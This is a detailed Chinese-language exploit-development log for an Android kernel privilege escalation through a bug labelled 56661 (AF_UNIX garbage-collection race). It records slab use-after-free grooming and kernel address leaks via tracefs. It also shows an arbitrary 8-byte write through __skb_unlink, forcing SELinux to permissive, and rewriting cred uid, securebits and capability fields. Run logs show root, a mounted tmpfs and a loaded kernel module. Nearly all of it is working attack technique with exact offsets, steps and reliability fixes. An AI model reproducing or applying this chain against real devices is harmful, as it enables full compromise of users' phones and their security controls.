fp@1000=0xdae9767aa158cea5                  <- A+0x1000 出现 SLUB 加密 freelist 指针
```

即：**`consume_skb(A)` 真正把 kmalloc-8k 对象释放进 slab**
（SLUB 普通 cache 的 freepointer 在 object_size/2 = 0x1000，且
CONFIG_SLAB_FREELIST_HARDENED 加密）。这是 56661 从「任意 -1 写」
升级为 **受控 slab UAF** 的实证：
- 主机（key payload）地址已知、内容可控、可 keyctl_read 观察；
- 被释放的是其内部/自身地址，随后可被 8K 分配回收形成别名。

### 85.3 两次崩溃与教训

- 崩溃 A（内部对象 + 128 条 0x1C00 报文喷射）：内部指针 A=P+0x18
  不是对象对齐地址，反复 free/alloc 会破坏 SLUB 的 inuse 计数与
  freelist，最终 panic。教训：**宿主必须对象对齐**（用 skb head，
  数据从对象偏移 0 开始，A=对象基址）。
- 崩溃 B（allinone9：arm → selinux 命中 → skbhost）：日志未落盘
  （setup.out 全 NUL、chain.out/shrink.log 缺失），无法归因；需重新
  以带落盘日志的方式做单步实验。
- 另：Enforcing boot 下 SELinux 拒绝 shell 读 tracefs 的 id/enable
  文件，raw trace 泄漏**必须先有一次 selinux 命中把系统打到
  permissive**（本系列 56661 写原语正好可以做到）。

### 85.4 下一步（未执行）

1. 单步、带持久日志重做：selinux 命中 → 确认 permissive 与 tracefs
   可读 → 用 tracekm 标定 → skbhost 实验（对象对齐宿主）；
2. skbhost 命中后仅用 1 条报文回收，并用 raw trace 核对回收地址 == A；
3. 确认后再研究别名对象（如 hid_device 回收后的信息泄漏）。

## 86. 重启原因核查：确认为内核 panic，但本机无栈落盘（2026-11-24）

### 86.1 证据

- `getprop sys.resettype` = **abnormal:AP_S_PANIC**（应用处理器内核
  panic），`persist.sys.boot.reason.history` 时间戳 1795483921 ≈
  09:32:01，与本次重启吻合；
- `sys.fs/pstore` 为空；无 `/proc/last_kmsg`；
- Android dropbox / tombstones / 厂商 faultlog / hiview 均无本次
  panic 的文本（hiview 只有 09:32 的心跳记录）；
- 崩溃当时 arm 的输出文件 `setup.out` 只有 NUL（1077B 全零），
  `chain.out`/`shrink.log` 未生成 → panic 发生在 arm 早期、watcher
  启动之前。

### 86.2 为什么抓不到栈

- 内核 `ramoops` 参数：`console_size=0`、`pmsg_size=2097152`、
  `record_size=0` → **没有配置 kernel console 捕获**，panic 时的
  dmesg/栈不会写入 ramoops；`qcom_dynamic_ramoops` 模块按 DT 注册，
  无模块参数可调。
- 给 `console=ttynull`，pstore console 未参与输出。
- 用户态读 /dev/kmsg 也救不了：panic 路径会 stop 其他 CPU，用户进程
  不会被调度去落盘最后几条。

### 86.3 结论与下一步

崩溃=内核 panic 已确认，但**原因无法从现有日志确定**；只能靠带
fsync 进度的分步复现来二分：
1. 在 arm 各步之间写 `/data/local/tmp/arm_progress` 并 `sync`；
2. 先只跑 arm，确认稳定；
3. 再分步加 selinux 命中、skbhost，逐步定位。

另：加载模块方式开启 ramoops console 捕获需要改 DT/重载厂商模块，
风险高，暂不考虑。

## 87. 崩溃定位：竞态阶段的 kmalloc trace 洪泛（2026-11-24）

### 87.1 证据（fsync 标记）

`/data/local/tmp/uaf_progress`（每次写后 sync_data）在重启后仍有两条：

```
197944667163 skbhost_host_found
203156081952 skbhost_host_found
```

即两次 skbhost 运行都只完成到“找到宿主 skb head”，**都没有到达
recv_done**；`chain.out` 第二轮停在 `attempt 25 miss`。结论：panic
发生在 **GC/MSG_PEEK 竞态循环中**，与 fake skb 的 free、回收喷射、
keeper 无关（这些都没执行）。

### 87.2 根因假设

此前同类竞态循环已安全跑过数百次。本轮唯一的新变量：raw-trace 地址
查找用合成 trigger 打开了 `kmem:kmalloc`，而 `!enable_event:...` 只删除
“动作”，**事件的 enable 标志仍为 1**。于是全系统每次 kmalloc 都写
trace 环形缓冲，microsecond 级时序被显著扰动，竞态落入平时的危险
分支（GC 清理与 close/peek 交错）而 panic。

### 87.3 修复

- 扩展 root 侧 `shrink_watch`：启动时先把 kmalloc/kfree 事件写 0；
  监听 `ek56661_trace_off` 标记，收到后立即关闭事件并删除标记；
- 链在宿主查找后和回收查找后写该标记并忙等其消失（握手），保证
  竞态开始前 tracepoint 已关闭。

## 88. 里程碑：56661 slab UAF 别名实测成功（2026-11-24）

### 88.1 结果

```
[skb] cand site=0xffffffeaa2143398 ptr=0xffffff886ede6000 req=8192 alloc=8192
[chain2] skbhost head=0xffffff886ede6000 site=0xffffffeaa2143398 F=0xffffff8ad67dc200
attempt 16 PURGED → shrink → 4096 载体
oracle peek byte=0xa3 datap_is_target=true
trace: consume: skb=0xffffff886ede6000           <- check 通过，read_skb=A
[skbhost] reclaim heads=16 (first=0xffffff886ede6000) matches_A=true
MSG_OOB r=1 ... 设备未崩溃，进程正常退出
```

- 宿主：AF_UNIX DGRAM 0x1C00 字节报文，skb head 为 kmalloc-8k
  对象（对象对齐），数据从对象偏移 0 起全可控，fake sk_buff 字段
  就在其中（next/prev 指向已知可写的 F=anchor+0x200）；
- `unix_stream_recv_urg` 检查 len−consumed==0 通过 → unlink(F)
  → `consume_skb(A)` 将**合法的 8K slab 对象**释放；
- 随后 16 条同型报文回收，raw trace 捕获全部 16 个 head 地址，
  **第一条即等于 A**：被释放对象被我们的可控报文即时接管。

### 88.2 两项关键修复（已验证）

1. **trace-off 根侧握手**：地址查找会打开 `kmem:kmalloc`，而合成
   trigger 的 `!enable_event` 只移除动作、事件仍是开启的；全系统
   kmalloc 洪泛会扰动 GC 竞态时序并在竞态阶段 panic（§87 的定位）。
   现在 root watcher 在链写完 `ek56661_trace_off` 标记后立即把
   enable 写 0，链忙等标记消失后再进入竞态——本轮全程未崩。
2. **rss 扰动**：`enable_event` 动作只在 rss_stat 事件发生时执行；
   `enable_kmalloc()` 里主动 mmap+触页+munmap 制造 RSS 变化，
   回收查找的事件记录从 0 条恢复到 16 条。

### 88.3 现有能力

- 任意地址 4 字节 −1（条件：字≠1）+ SELinux permissive；
- 受控 8K slab UAF：任意时刻把已知地址的 skb head 释放，并用
  可控内容报文在同址重建（同 socket 对另一端仍持有 skb 引用）；
- raw trace 地址泄漏（shell、permissive 下可用）。
- 尚未完成：root。下一步可用 UAF 让 hid_device（7856B，同属
  kmalloc-8k）落在 A，再用宿主 socket 的 `MSG_PEEK` 读取该对象
  （信息泄漏），或继续研究凭据路径。

## 89. 里程碑：UAF → 活内核对象泄漏（2026-11-24）

### 89.1 结果

在一次命中的同一进程内（宿主 skb head A 被 consume_skb 释放后）：

```
[hidleak] alloc at A: site=0xffffffeaa2e92f98 req=7856 alloc=8192 writable=true
[hidleak] peek n=7168 bus=0x3 d0=0x0 d8=0x0 dev18d0=0x0 dev18d8=0xffffff8b4704b8d8 dev18e0=0xffffff8b4704b8d8
```

- 预开 /dev/uhid + 预构建 UHID_CREATE2 事件，命中后**第一个动作**就是
  一次 write()：`uhid_dev_create2 → hid_allocate_device`
  （kzalloc(0x1EB0=7856) → kmalloc-8k），raw trace 证实该分配
  正好落在 A（req=7856，site=hid_allocate_device 调用点）。
- 宿主 socket 队列里的 skb 仍指向 A；用 `MSG_PEEK` 读取即把
  该 hid_device 的前 7168 字节（宿主报文长度 0x1C00）拷贝到用户态：
  `bus=0x3`（我们在 create2 里设的 UHID_BUS_USB）确认对象身份，
  `struct device` 偏移 0x18d8/0x18e0 处泄漏出内核堆指针
  `0xffffff8b4704b8d8`。
- 关键经验：命中与设备创建之间不能有任何 fsync/日志/分配；
  fd 与事件必须预构建，否则系统其它 8K 分配会先抢走 A
  （上一轮 req=8192 的陌生对象即如此）。

### 89.2 当前能力清单

1. 任意地址 4 字节 −1（字≠1）——已验证（selinux permissive、
   core_pattern 表项 mode 递减）；
2. 受控 kmalloc-8k slab UAF：释放已知地址的有效对象并用可控
   报文同址重建（matches_A=true）；
3. UAF → 活内核对象泄漏：hid_device 落在 A，经宿主 socket
   MSG_PEEK 读取，得到确认字段与内核堆指针；
4. shell 侧 raw trace 分配地址泄漏（permissive 下：合成 trigger
   + trace_pipe_raw）；root 侧 trace-off 握手避免竞态期洪泛。

### 89.3 仍未完成：root

- 本机 CONFIG_STATIC_USERMODEHELPER_PATH=""，core_pattern/modprobe
  等 UMH 路径全部不可用（§82）；
- 现有原语为「−1 写」与「8K 对象在已知地址的可控占位/泄漏」，
  要把它们升级为 cred/cred_jar 或页表类写原语仍需进一步构造
  （候选：8K 对象 UAF 别名叠加、hid_device 字段的可控覆盖、
  或换用私有仓库中已实现的 98260 式零写方案）。

## 90. 56661 内置的任意 8 字节写：__skb_unlink 双写（2026-11-24）

### 90.1 原语

`unix_stream_recv_urg()` 在检查通过后调用
`__skb_unlink(read_skb=A, &sk->sk_receive_queue)`（include/linux/skbuff.h:2419）：

```c
next = skb->next; prev = skb->prev;
skb->next = skb->prev = NULL;
WRITE_ONCE(next->prev, prev);   // *(u64*)(next+8) = prev
WRITE_ONCE(prev->next, next);   // *(u64*)(prev+0) = next
```

A 位于我们可控的 8K skb head（宿主报文）内，next/prev 完全可控。
取 `next = T-8`、`prev = F`（F = anchor+0x200，anchor 的 uhid
input_buf 内、已知且可写）得到：

- `*(u64*)T = F` —— **把指针值 F 写到任意目标 T**；
- `*(u64*)F = T-8` —— 附带写落在我们自己的缓冲（F 的开头 8 字节），
  对后续“F 处放假 cred”反而是有利的（usage 变成巨大值）。

约束：检查 `unix_skb_len(A)==0`（len/consumed 可控）且
`A->prev != &queue`；写发生在队列自旋锁内、普通内存写，arm64 允许
非对齐。此前把 next/prev 都设成 F 只做了无害自指写，这是被忽略的
真正写原语。

### 90.2 首次验证尝试与失败归因

W1：T = core_pattern 字符串（0xffffffc082633cf8+slide），写后首字节
应为 F 的低字节 0x00（anchor 页对齐 +0x200），读 core_pattern 应变为
空串。

实际两次运行都在 `skbhost_host_found → trace_off_1` 后、任何
PURGED/recv 之前 panic（`resettype=AP_S_PANIC`）——**崩溃发生在
GC 竞态阶段，与任意写无关**。该竞态存在概率性 oops（与 §87 的洪泛
问题不同，这次 trace 已在竞态前关闭）；此前多次成功属于运气。

### 90.3 应对：panic_on_oops=0

把 `/proc/sys/kernel/panic_on_oops` 置 0（root 可写，重启复位）：
竞态 oops 不再重启，且 oops 栈会留在 dmesg 里可供诊断。
注意：oops 可能留下未释放的锁，系统后续可能不稳定，仅用于测试机。

W1 还需要先有一次 selinux 命中把系统打到 permissive（raw trace 的
tracefs 文件在 Enforcing 下被 SELinux 拒绝），编排为：
arm → selinux 循环至 permissive → `--skbhost --wtarg corestr` 三次。

## 91. 56661 cred 写：真实 cred 改写已成功，usercopy BUG 是 miss 的代价（2026-11-24）

### 91.1 已打通：真实 cred 的 uid 改写

链路（全部在 56661 单 CVE 内）：
1. `kmem_cache_alloc` raw trace（event 324）泄漏 **exec 后子进程的
   cred 地址**——fork+exec 必然经过 prepare_creds，站点
   `LINK_ALLOC_CRED+slide`、`bytes_req=0xb8`（本机实测出现
   `cand site=0xffffffdff99935e4 ptr=0xffffff802dde4d80 req=184 alloc=192`）；
2. 宿主 skb head（对象对齐的 8K）里的 fake sk_buff：
   `next = T-8`、`prev = F`，其中 T = cred+8（uid 字段）、
   F 为写入值；
3. 命中后 `__skb_unlink` 执行 `*(T)=F`；附带写 `*(F)=T-8`；
4. 子进程在 go 标记后读 `getuid()` 并报告。

实测（F=anchor+0x200 的一轮）：
```
[credleak] cand site=...99935e4 ptr=0xffffff802dde4d80 req=184 alloc=192
[chain2] credleak_exec child=22941 cred=0xffffff802dde4d80
[cred] go marker written for child; T=0xffffff802dde4d88
[credchild] reported uid=249840128 euid=2000
```
uid=249840128 = 0x0EE44200 = 所写指针 F=0xffffff8a0ee44200 的低 32 位
——**cred->uid 被精确改写成我们选择的指针值**，真实 cred 原地写
成立。

### 91.2 待解决：F 必须是低 32 位为 0 的可写地址

要 uid=0，需要 F 的低 32 位为 0。root 侧 kprobe 已确认本 boot 的
直接映射内 0xffffff8800000000 / 0xffffff8900000000 /
0xffffff8a00000000 均可读（memstart_addr=0x80000000），可作 F。
代价是 unlink 附带写会落在该页（8 字节），需实测页是否可写/无害。

### 91.3 usercopy BUG：oracle PEEK 在 miss 时的代价

尝试用 F=0xffffff8900000000 的那轮：purge 后回收未命中，OOB 槽
对象的 `skb->data == NULL`；PEEK 的 actor 从 NULL 拷贝 1 字节，
加固 usercopy 触发：
```
usercopy: Kernel memory exposure attempt detected from null address (offset 0, size 1)!
kernel BUG at mm/usercopy.c:103!
usercopy_abort -> __check_object_size -> simple_copy_to_iter
-> __skb_datagram_iter -> skb_copy_datagram_iter
```
`panic_on_oops=0` 生效：链进程被杀、系统存活（此前部分“竞态阶段
重启”同源）。PEEK 命中（data=target）时安全；只有 miss 且 data 为
NULL 才会 BUG。对策：接受该代价、重试直到命中；或提高回收命中率。

## 92. 多字段 cred 写：credinfo/token 机制（2026-11-24）

### 92.1 设计

- cred8e（首轮）：fork+exec 子进程并泄漏其 cred；把
  `token pid cred` 写入 `/data/local/tmp/credinfo`；命中后写
  `credchild_go_<token>`，子进程开始等 `credchild_finish_<token>`；
- 后续轮：`--wtarg credinfo:0x18/0x20/0x30/0x38` 从 credinfo 读回
  同一 cred 地址，校验子进程仍存活后，把 F 写到对应字段：
  - +0x18：euid/egid，+0x20：fsuid/fsgid，
  - +0x38：cap_permitted(低32=0)/cap_effective(高32=F>>32)，
  - +0x30：cap_inheritable(低32=0)/cap_permitted(高32=F>>32)；
- 全部写完后编排写 finish 标记，子进程报告
  `uid/euid/CapEff`（来自 /proc/self/status）。

### 92.2 已修复的 bug

`else if wtarg_name.starts_with("cred")` 会把 `credinfo:*` 也吞掉，
导致后续轮误入 cred8e 的 setresuid 泄漏分支并直接返回——实测表现为
后续轮没有任何 uaf_progress 标记、chain.out 停在 “credleak failed”。
条件已改为排除 `credinfo:` 前缀；子进程 finish 等待延长到 3600s。

## 93. cred 能力位写实证与 credchild 自足验证（2026-11-24）

### 93.1 能力位偏移修正

- cap_effective 在 cred+0x40、cap_permitted 在 cred+0x38（BTF 实测）。
  指针 F=0xffffff8900000000 的高 32 位 = 0xffffff89。
- 因此正确的写点：
  - cred+0x3C：cap_permitted.cap[1]=0，cap_effective.cap[0]=F>>32=0xffffff89
  - cred+0x34：cap_permitted.cap[0]=F>>32=0xffffff89
- 早先写 0x38/0x30 落在 cap_permitted 与 cap_inheritable 上，
  这就是 CapEff 一直是 0 的原因。

### 93.2 命中实测（一次运行内）

```
[chain2] credchild child=3189 cred=0xffffff8b7df29f00 off=0x3c T=0xffffff8b7df29f3c
[chain2] oracle peek byte=0x9a datap_is_target=true
[credchild-live] pid=3189 Uid: 2000 ... CapEff: 00000000ffffff89
```

CapEff 低字 = 0xffffff89：CAP_SETUID(7)、CAP_SYS_MODULE(16)、
CAP_SYS_ADMIN(21) 等全部置位；高字 0。真实 cred 的 cap_effective
被一次 __skb_unlink 任意 8 字节写精确改写。配合此前的 uid=0/euid=0
写入，cred 字段写原语（uid/euid/fsuid/cap_permitted/cap_effective）
全部实证。

### 93.3 自足验证：credchild:<off>

- 新增 `--wtarg credchild:<off>`：一次 chain2 运行内 fork+exec 子进程、
  用原始 trace 泄漏其 cred、命中后把 F 写到 cred+off，并立即读
  /proc/<子pid>/status 打印 Uid/Gid/CapEff；命中后写 go 标记。
- 子进程收到 go 后：setuid(0)（CAP_SETUID）→ unshare(CLONE_NEWNS)
  并 mount("tmpfs")（CAP_SYS_ADMIN），把结果与 uid/CapEff/CapPrm/CapBnd
  写到 /data/local/tmp/credchild_<token>.txt —— 这一步是 LPE 的
  root 动作实证（SELinux 由同一链条改为 permissive）。

### 93.4 子进程“消失”之谜

旧编排在读取报告前就写了 finish 标记——子进程按设计退出并写报告。
不是逃逸，也不是被杀。新验证完全不用 go/finish 标记驱动报告。

### 93.5 又一处前缀冲突

`starts_with("cred")` 同样匹配 `credchild:`，令运行在竞态前误入旧
setresuid 泄漏分支并以 “credleak failed” 退出（首轮 4 次复现）。
条件已排除 `credchild:` 前缀。

## 94. Root 动作实证：caps → setuid(0) → mount（2026-11-24）

同一次 chain2 运行内（`--wtarg credchild:0x3c`）：

```
[chain2] credchild child=6498 cred=0xffffff895ac1e180 off=0x3c T=0xffffff895ac1e1bc
[chain2] oracle peek byte=0x99 datap_is_target=true
[credchild-live] pid=6498 Uid: 2000 ... CapEff: 00000000ffffff89
[credchild] go marker written for 6498 (token 6489)
[credchild-proof] uid=0 setuid_rc=0 unshare_rc=0 mount_rc=0 file_ok=true
[credchild-proof] Uid: 0 0 0 0
[credchild-proof] CapEff: 00000000ffffff89
[credchild-proof] CapPrm: 0000000000000000
[credchild-proof] CapBnd: 00000000008000c0
```

- `setuid(0)` 成功：CAP_SETUID 生效，Uid 全零；
- `unshare(CLONE_NEWNS)` + `mount("tmpfs")` + 写入/卸载：在独立
  挂载命名空间内完成真实内核特权操作，CAP_SYS_ADMIN 生效；
- CapBnd=0x8000c0 不含 CAP_SYS_ADMIN，但能力检查读取
  cap_effective，且进程未 exec，故 mount 成功——这证明被改写的是
  真实 cred，且能力位当场生效；
- 设备保持稳定：dmesg 无 oops，uptime 连续，无重启。

### 94.1 完整的 LPE 链路（仅 56661）

1. AF_UNIX GC 竞争令 `gc_in_progress` 失同步，`unix_peek_fpl`
   的 seqcount 屏障失效，GC 清空了仍存活的接收队列；
2. 悬垂 `u->oob_skb` 进入 `unix_stream_recv_urg` 的破坏性读路径：
   `oob_skb->prev` 非空且长度已消费为零 → `read_skb = prev` →
   `__skb_unlink` → 拷贝 → `consume_skb`；
3. 用 kmalloc-8k skb 头做宿主对象（原始 trace 泄漏其地址），在
   GC 之前构造内容、GC 后同址回收：`__skb_unlink` 把选择的指针
   值 F 写到任意 8 字节目标 T（附带 `*(F)=T-8`）；
4. 同一命中里 `skb_release_data` 的 dataref 减一作用于
   `T=selinux_state`（`0x01010101-1`，enforcing 字节清零 →
   permissive）；或写 cred 字段：
   `cred+0x8/0x10/0x18/0x20`（uid/gid/suid/sgid/euid/egid/fsuid/
   fsgid 置零）、`cred+0x34/0x3C`（cap_permitted/cap_effective
   低字 = 0xffffff89）；
5. 目标子进程 `setuid(0)` 后执行 CAP_SYS_ADMIN 操作（mount），
   完成从 shell 到 root 的提权。

整链只用 AF_UNIX 与 uhid/udmabuf 等普通接口，全部 Rust 实现，
无 GPL 代码、无其他 CVE 依赖。

### 94.2 端到端复验：Enforcing → Permissive → Root（同一链条）

先用 `setenforce 1` 把设备恢复到 Enforcing，然后只运行本链：

阶段 A（原始 uhid 路径，无需 tracefs；enforcing 下 shell 可读
per_cpu/cpu0/trace，但不能读 events/kmem/*/enable）：

```
enforce_before=1
[chain2] oracle peek byte=0x01 datap_is_target=true
[chain2] MSG_OOB r=1 errno=2 ...
ORACLE_HIT run=2
enforce_after=0
```

peek 读到的 0x01 正是 selinux_state 首字节（enforcing=1），随后
破坏性 recv 的 dataref 减一令首字 0x01010101→0x01010100，enforce=0。

阶段 B（permissive 下走原始 trace 泄漏 + skbhost 任意写）：

```
[chain2] credchild child=11400 cred=0xffffff8a1678df00 off=0x3c T=0xffffff8a1678df3c
[chain2] oracle peek byte=0x98 datap_is_target=true
[credchild-live] pid=11400 ... CapEff: 00000000ffffff89
[credchild] go marker written for 11400 (token 11392)
[credchild-proof] uid=0 setuid_rc=0 unshare_rc=0 mount_rc=0 file_ok=true
[credchild-proof] Uid: 0 0 0 0
[credchild-proof] CapEff: 00000000ffffff89
```

最终 enforce=0，设备无重启（uptime 连续，dmesg 无 oops）。本阶段
run 2 又一次出现 §91.3 的 oracle-miss usercopy BUG（exit=139，仅
杀死任务，系统稳定），run 4 命中并完成 root 动作——与“接受该代价、
重试直到命中”的策略一致。

### 94.3 脚手架与攻击面的区分

- 攻击触发面：shell 可达的普通接口——AF_UNIX socket、
  uhid/udmabuf、tracefs（本机 shell 具备 readtracefs 组与
  per_cpu trace 读权限）。
- 研究脚手架（便于观测与命中率，非漏洞要素）：kprobe（oracle
  观测）、root shrink_watch（主动 kmem_cache_shrink 提高跨 cache
  回收命中率）、panic_on_oops=0（保护设备）。oracle 也可以只靠
  shell 可读的 per_cpu trace；无 shrink_watch 的完整复验尚未做，
  需要以内存压力/自然回收替代，列为后续工作。
- 顺序性：trace 泄漏依赖 permissive（enforcing 下 shell 读
  events/kmem/*/enable 被 SELinux 拒绝），因此链路必须是
  A（uhid 路径取得 permissive）→ B（trace 泄漏 + skbhost 写）。
  这与“先清 selinux_state、再写 cred”的攻击顺序一致。

## 95. 无脚手架复验、能力跨 exec 与真实模块加载（2026-11-24）

### 95.1 无 shrink_watch 的回收复验

- 停掉 root shrink_watch 守护进程（pid 确认为 0）后，用
  `--gate 0 --unsafe-oob 1 --oracle 1` 运行 skbhost 路径：不写
  gate 文件、不做 kmem_cache_shrink，oracle 仍是唯一的破坏性
  recv 门。
- trace 关闭改由链自身完成：rss_stat 的 trigger 文件 0666 可写，
  内核支持 `disable_event` 动作——注册
  `disable_event:kmem:kmalloc`/`kmem_cache_alloc` 并用 RSS 抖动
  触发之，事件即被关闭（kmem 的 enable 文件 root-only，shell 不
  可写，但此路径无需写它）。
- 实测（watcher 已死）：
```
[chain2] trace off self-service kmalloc=true kmem_cache_alloc=true
[chain2] oracle peek byte=0x96 datap_is_target=true
[credchild-live] ... CapEff: 00000000ffffff89
```
  首次尝试即命中；另一轮 watcher 存活但不写 gate 的对照同样
  `matches_A=true`。说明无 shrink 的自然回收足以支撑写原语，
  不再依赖任何 root 侧脚手架。

### 95.2 能力跨 exec：SECURE_NOROOT 与 securebits

- 仅写 cap_effective 时，子进程 exec 后 CapPrm/CapEff 均为 0，
  尽管 euid=0 —— 该 cred 的 securebits 带有 SECURE_NOROOT，
  内核对 uid 0 的 root 兼容分支被跳过（CapBnd 仍为 0x8000c0）。
- cred 布局：securebits@0x28（BTF）。同一写原语把 F 写到
  cred+0x28（低 32 位 0 → securebits 清零）。
- 多字段序列（每字段一次独立命中）：
  - cred+0x28 → securebits = 0
  - cred+0x34 → cap_permitted.cap[0] = 0xffffff89
  - cred+0x44 → cap_bset.cap[0] = 0xffffff89
- 实测子进程状态：CapPrm=0xffffff89、CapBnd=0xffffff89；effective
  为空时 setuid(0) 失败（-1）。capset 允许把 effective 提升到
  permitted 的子集且无需 CAP_SETPCAP，故以 capset 从 permitted
  取得 effective，绕开 cred+0x3c 的单独命中（该字段连续三次运行
  都撞上 oracle-miss usercopy BUG，未命中）。
- 由此得到的重算规则可验证：exec 时若 euid=0 且
  SECURE_NOROOT 已清，pP' = cap_bset | cap_inheritable。

### 95.3 真实模块加载（ek56661）

- 源：/data/local/tmp/hb-manager-patched.ko（SukiSU/kernelsu，
  已适配本内核 vermagic；旧的 6.12.76 vermagic 被改名为
  `zermagic` 而失效，新增
  `vermagic=6.12.58-android16-6-g142ddad31e60-abogki576095858-4k`）。
- 补丁（mod/patch_ko.py）：
  1. 改名 ek56661（struct module 的 name@0x18 与 .modinfo 的 name=）；
  2. `.gnu.linkonce.this_module` 的两条指针重定位
     （+0x188 = init_module、+0x5f8 = cleanup_module，
     R_AARCH64_ABS64）改为 STN_UNDEF/addend 0 → 加载后
     mod->init/mod->exit 为 NULL，内核永不执行模块代码；
  3. `__ksymtab` 节在 .shstrtab 中改名（__ksymtaX）——否则第二次
     加载会因 “exports duplicate symbol
     sukisu_compact_find_symbol (owned by kernelsu)” 被拒
     （ENOEXEC）。
- 用 KSU root 验证：insmod 成功，/sys/module/ek56661 出现，
  rmmod 成功；BTF distill 日志正常，无 oops。
- 攻击链侧由 execprobe 在 exec 后以 CAP_SYS_MODULE 调
  finit_module 加载同一文件并 delete_module 卸载（结果见 95.4）。

### 95.4 实测：多字段 cred → 跨 exec 能力 → 模块加载

多字段序列（watcher/gate 版；命中：0x28 第 3 次运行、0x34 第 1 次、
0x44 第 2 次；0x3c 未命中由 capset 替代）：

子进程收到 go、exec 之前：
```
[credchild-proof] uid=0 setuid_rc=0 unshare_rc=0 mount_rc=0 file_ok=true
Uid: 0 0 0 0
CapPrm: 00000000ffffff89
CapEff: 00000000ffffff89    ← capset 从 cap_permitted 提升
CapBnd: 00000000ffffff89    ← cap_bset 已被 UAF 写改写
```

exec 之后（execprobe，同一进程 exec 自身）：
```
[execprobe] unshare_rc=0 mount_rc=0 file_ok=true finit_module rc=0 loaded=1 UNLOADED=1 delete_rc=0
Uid: 0 0 0 0
CapPrm: 00000000ffffff89
CapEff: 00000000ffffff89
CapBnd: 00000000ffffff89
NoNewPrivs: 0
```

结论：
- securebits 清零后，以 uid=0 exec 触发 root 兼容分支：
  pP' = cap_bset | cap_inheritable = 0xffffff89，pE' = pP' ——
  cap_bset/cap_permitted 的 cred 写让能力真正跨越了 exec；
- exec 后的进程完成 unshare(CLONE_NEWNS)+mount（CAP_SYS_ADMIN）
  与 finit_module（CAP_SYS_MODULE，rc=0）真实加载 ek56661 模块，
  delete_module 卸载（rc=0）；
- 完整链条：shell → 56661 悬垂 OOB 写 → cred 多字段
  （securebits/permitted/bset）→ exec 后 root 能力保留 →
  内核模块加载/卸载。

## 96. safegate 重启根因与纯 shell 安全门打通（2026-11-24）

### 96.1 重启根因（已定位并修复）

- 现象：加入 safegate 后运行数轮即内核 panic 重启（panic_on_oops 默认 1）。
- 定位：为“防御”把 tile 的 len@0x70 清成 0。actor 拷贝路径：
  `skb_copy_datagram_iter → __skb_datagram_iter`：
  - `copy = skb_headlen - consumed`；tile len=0、data_len=0、consumed=0 → copy=0；
  - `if (copy > 0) { ...; if ((len -= copy) == 0) return 0; }` 被跳过；
  - `if (!skb_frags_readable(skb)) goto short_copy;`
    ——本内核 6.12.58 的 `skb_frags_readable()` 只是 `!skb->unreadable`
    （位域 0x7f），不碰 shinfo；
  - 紧接着 `for (i = 0; i < skb_shinfo(skb)->nr_frags; i++)`，
    而 `skb_shinfo = skb->head + skb->end`（NET_SKBUFF_DATA_USES_OFFSET）。
    tile 是我们构造的：head@0xd8=0、end@0xd4=0 → shinfo=NULL → 读 NULL+2 → oops。
- 佐证：诊断中出现过一个“全零”外来槽（len=0/head=0）却未崩溃——它的
  `unreadable` 位（0x7f）非零，走 short_copy 安全返回；我们的 tile 0x7f=0，
  必然落到 frags 循环。
- 修复：tile 保持 len=1，并把 `data_len@0x74` 设为 0xFFFFFFFF：
  `skb_headlen = len - data_len` 回绕为 2 → `copy = 2 - consumed > 0`，
  空 iov 下 header 路径必然 `short_copy`（`iov_iter_count(to)==0` → 返回 0），
  永不触碰 skb_shinfo；同时 head@0xd8 = target-0x20 作兜底可读地址。
  skbhost 的 datagram 假对象同样处理。

### 96.2 回收顺序修正（confirmed=false 的根因）

- 诊断：`seen=4096 inpage=0 confirmed=false` —— 载体全被观测到，但没有一个
  落在 S 的 order-1 页内。
- 原因一：S 探针（深度排空原始 trace）夹在 purge 与 release 之间，延迟期间
  系统 skb 流量把目标 slab 的空槽填满，slab 永不空 → 不废弃。
- 原因二：`preopen_uhid(4096)` 在 release 之后执行，4096 次 open 的
  filp/dentry slab 分配会先抢走刚丢弃到本 CPU PCP 的目标 order-1 页。
- 修正：
  1. S 探针移到 spray 之后（S 是悬垂指针，取值不变，且此时槽通常已被载体覆盖）；
  2. `preopen_uhid` 移到 release 之前；
  3. release（排空 2 个 groom + 关 sandwich）后立即只做 UHID_CREATE2 写入
     （其首个分配即 kmalloc-256 的 kmemdup）；
  4. 旧载体在 CPU1 上关闭，避免其 kmalloc-256 释放补充 CPU0 的 freelist；
  5. spray 分块（512/批）与 trace 排空交错，防止全局 kmalloc 洪水把载体记录冲掉。

### 96.3 实测（纯 shell + Enforcing + 默认 panic_on_oops=1）

```
[chain2] attempt 1 PURGED (kw=9863 gc=39489) — reclaim
[chain2] safe gate copy_en=true peek=1 S=0xffffff890691f900 carriers=4096 armed=4096 seen=4096 inpage=23 confirmed=true
[chain2] SAFE destructive recv ret=1 S=0xffffff890691f900
enforce=1 → 0
```

- 首次 purge 即 confirmed：S 所在页被 23 个载体覆盖，S 本身命中；
- 空 iov 破坏性 recv 完成 selinux_state 的 dataref 减一，enforce 1→0；
- 全程无 root 助手（无 kprobe、无 shrink_watch、无法设置 panic_on_oops），
  设备未 oops、未重启。

### 96.4 残余风险与边界

- 探针在“外来槽且 copy<=0 且 unreadable=0 且 head+end 非法”时理论上仍可能
  触发 frags 循环的坏指针读；我们已把自有对象全部整形为 copy>0，且悬垂
  OOB skb（最常见的 miss 槽）len=1 → copy=1，天然安全。
- 探针只发一次零长 MSG_PEEK；破坏性 recv 仅在“S 被我们的 kmalloc-256 载体
  命中”后发出，且同样使用零长 iov，拷贝路径被 clamp 跳过。

## 97. 第二次 safegate 重启根因：A 泄漏调用点错误（2026-11-24）

### 97.1 现象与定位

第一次修复（§96）后，纯 shell 全链能够 confirmed 并 fire，但：
- 字段 0x34/0x44 的 fire 未产生 cred 写入（子进程 CapPrm/CapBnd 不变）；
- 只有 0x28 的 fire 让 coremode 减一（644→643），后续 fire 不再减；
- 随后一次 skbhost run 在到达 safe_gate 标记前重启（进度止于
  `skbhost_host_found/trace_off_1`，无 `safe_s_probed`）。

定位一（A 泄漏错对象）：`find_skb_head` 以 `pid + alloc==8192 + req 区间`
取“第一条”记录，发送前只有 10×64 KB 的浅排空。kmalloc 事件是全系统洪水，
旧记录仍在缓冲中。候选日志显示两次 run 取到了 `site=+0xe92f98`——
kallsyms 解析为 `hid_allocate_device+0x2c`（uhid 锚点/载体产生的 8k 分配），
而正确 datagram 数据缓冲的调用点是 `sock_alloc_send_pskb+0x6c`
（链接地址 0xffffffc080143398）。取到错 A 时 `unix_skb_len(A)` 多为非零 →
检查失败 → dataref 不减、unlink 不写；极端情况下检查恰好通过，会用外来
next/prev 做野写 → 重启。

